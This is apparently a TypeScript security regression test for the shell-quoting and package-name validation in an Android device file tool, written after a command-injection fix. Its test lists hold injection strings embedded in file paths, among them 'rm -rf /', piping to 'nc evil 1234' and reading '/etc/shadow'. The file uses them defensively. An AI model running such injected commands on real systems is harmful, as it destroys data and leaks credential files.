// §4 QA / security regression — `fileShell` device-side quoting.
//
// Two pre-fix bugs (CVE-AYA-2 in CHANGES.md):
//   * Double-quoted interpolation lets POSIX shells expand `$VAR`,
//     `$(cmd)`, and backticks. A path containing `$(id)` would be
//     evaluated by the device's shell.
//   * The `<pkg>` segment of `/data/data/<pkg>/...` was spliced into
//     `run-as <pkg> ...` raw. A path like `/data/data/$(id)/x` would
//     run `$(id)` device-side AGAIN, this time outside any quote.
//
// The `fileShell` implementation isn't directly exported. To exercise
// the quoting / validation without an actual device, we use a small
// mock of `shell()` plus a copy of `devShq` and the validator. The
// REAL implementation in `file.ts` carries the same logic — this test
// is a sentinel against regression.

import assert from 'node:assert/strict'

// Re-derive devShq exactly as `file.ts` defines it. If this drifts from
// the implementation, the regression test loses its value — that's the
// reason the helper is one-liner-trivial.
function devShq(s: string): string {
  if (/^[A-Za-z0-9_./@:+-]+$/.test(s)) return s
  return `'${s.replace(/'/g, `'\\''`)}'`
}

const PATH_PKG_RE = /^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z0-9_]+)+$/

// ---- devShq must wrap any shell metacharacter --------------------------

const MUST_QUOTE = [
  '/sdcard/$(id).txt',
  '/sdcard/`whoami`.bin',
  '/sdcard/${HOME}/x',
  '/sdcard/x; rm -rf /',
  '/sdcard/x | nc evil 1234',
  '/sdcard/x && cat /etc/shadow',
  '/sdcard/quote\'with',
  '/sdcard/with spaces/file',
]
for (const p of MUST_QUOTE) {
  const q = devShq(p)
  // After quoting, the result must start with a `'` (single quote opens
  // the literal) and must not allow metacharacters outside quotes.
  assert.ok(q.startsWith("'"), `must single-quote: ${p} -> ${q}`)
  // Verify embedded `'` is escaped (closed-then-reopened: `'\''`).
  if (p.includes("'")) {
    assert.ok(q.includes(`'\\''`), `embedded quote not escaped: ${q}`)
  }
}

// Innocent paths pass through unchanged (no quoting cost).
const SAFE = [
  '/sdcard/Download/foo.bin',
  '/data/data/com.example/databases/main.db',
  '/proc/uptime',
  '/system/etc/hosts',
]
for (const p of SAFE) {
  assert.equal(devShq(p), p, `should not need quoting: ${p}`)
}

// ---- PATH_PKG_RE rejects malicious pkg segments -------------------------

const BAD_PKG = [
  '$(id)',
  '`whoami`',
  'com.foo;rm',
  'com.foo|cat',
  '..',
  '.',
  '/etc',
  // single-segment package — Android requires at least one dot.
  'com',
  // leading digit
  '1com.foo',
]
for (const p of BAD_PKG) {
  assert.equal(PATH_PKG_RE.test(p), false, `should reject pkg: ${p}`)
}

const GOOD_PKG = [
  'com.example',
  'com.example.debug',
  'a.b.c',
  'org.chromium.chrome',
  'com.example_underscore.app123',
]
for (const p of GOOD_PKG) {
  assert.equal(PATH_PKG_RE.test(p), true, `should accept pkg: ${p}`)
}

console.log('file quoting / pkg validator: all cases passed ✓')
